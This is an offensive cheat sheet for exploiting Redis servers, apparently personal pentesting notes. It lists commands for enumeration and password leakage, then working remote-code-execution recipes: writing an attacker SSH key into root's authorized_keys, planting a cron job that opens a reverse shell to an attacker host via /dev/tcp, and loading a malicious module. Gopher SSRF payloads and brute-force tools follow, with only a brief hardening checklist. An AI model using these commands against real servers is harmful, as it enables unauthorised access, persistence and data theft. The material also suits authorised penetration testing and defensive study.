
## 🔍 1. **Basic Enumeration Commands**

These commands give you initial info once connected (via `redis-cli` or raw TCP):

| Command | Description |
| --- | --- |
| `INFO` | Dumps server info including version, memory, clients, etc. |
| `CONFIG GET *` | Dumps all configuration parameters (can leak paths, passwords). |
| `CONFIG GET dir` | Shows DB directory path – useful for RCE via file writes. |
| `CONFIG GET dbfilename` | Shows DB filename – used with `SAVE`. |
| `CLIENT LIST` | Lists connected clients (IP, flags, etc.). |
| `MONITOR` | Debug command showing real-time Redis activity. |
| `KEYS *` | Lists all keys (can be heavy). Use with patterns. |
| `TYPE <key>` | Shows the type of a key. |
| `DUMP <key>` | Dumps serialized value of key (can help in offline analysis). |
| `SCAN` | Safer than `KEYS` for enumerating large DBs. |

* * *

## 🔐 2. **Authentication & Access Control**

| Command | Description |
| --- | --- |
| `AUTH <password>` | Authenticate to Redis (if protected). |
| `CONFIG GET requirepass` | May leak the password (if unprotected). |
| `ACL LIST` | In Redis 6+, shows ACLs (usernames, permissions). |
| `ACL GETUSER <username>` | Details about a specific user. |

* * *

## 💥 3. **Misconfiguration Abuse / RCE / Persistence**

If `CONFIG` is enabled (common in older or misconfigured instances):

### 3.1 Write SSH key (classic Redis RCE)

```bash
# Set malicious SSH pubkey
SET crackit "\n\n<attacker's ssh pub key>\n\n"
# Change dir to /root/.ssh/
CONFIG SET dir /root/.ssh/
# Set filename to "authorized_keys"
CONFIG SET dbfilename "authorized_keys"
# Save DB to write file
SAVE
```

### 3.2 Write a cronjob for reverse shell

```bash
SET payload "* * * * * bash -i >& /dev/tcp/attackerip/4444 0>&1"
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SAVE
```

### 3.3 Redis module loading (Post-Redis 4.0+)

```bash
MODULE LOAD /tmp/exploit.so
```

> You’d need to upload the `.so` file via writable config path, like `/tmp`.
![[Pasted image 20250925121439.png]]
* * *

## 🗂️ 4. **Data Extraction / Key Dumping**

| Command | Description |
| --- | --- |
| `KEYS *` | Dump all keys |
| `GET <key>` | Get string values |
| `HGETALL <key>` | Get hash values |
| `LRANGE <key> 0 -1` | Get full list values |
| `SMEMBERS <key>` | Dump a set |
| `ZRANGE <key> 0 -1 WITHSCORES` | Dump sorted set |
| `MGET key1 key2 ...` | Batch get multiple keys |
| `SAVE` | Force dump of DB (RDB file) |
| `BGSAVE` | Async dump of DB |

* * *

## 🧪 5. **Command Execution via SSRF / Deserialization**

### SSRF to Redis (via Gopher)

```txt
gopher://127.0.0.1:6379/_*1\r\n$4\r\nINFO\r\n
```

Gopher payloads are useful for chaining SSRF into Redis command injection.

* * *

## 🔒 6. **Security Testing / Hardening Checkpoints**

| What to Check | How |
| --- | --- |
| Redis version | `INFO` |
| Auth required? | Try `AUTH` or see `CONFIG GET requirepass` |
| Remote bind? | Check `CONFIG GET bind` |
| Dangerous modules | `MODULE LIST` |
| Save file location | `CONFIG GET dir` + `dbfilename` |
| Exposed ports | Check via `nmap`, `masscan`, etc. |
| Web apps using Redis? | SSRF, cache poisoning, deserialization, etc. |

* * *

## 🧰 7. **Useful Tools**

* **redis-cli** — Official Redis client
    
* **redis-dump** — For dumping/exporting keys
    
* **nmap scripts**:
    
    * `nmap -p 6379 --script redis-info <target>`
        
* **Medusa/Patator/BruteSpray** — For brute-forcing Redis AUTH
    
* **Gopherus** — Generate SSRF-to-Redis gopher payloads
    

* * *

## 🧨 8. **Payload Example: Exploiting Redis via SSRF (Gopher)**

```bash
echo -ne '*1\r\n$4\r\nINFO\r\n' | nc <redis-ip> 6379
```

Or with gopher:

```
gopher://127.0.0.1:6379/_*1\r\n$4\r\nINFO\r\n
```

* * *
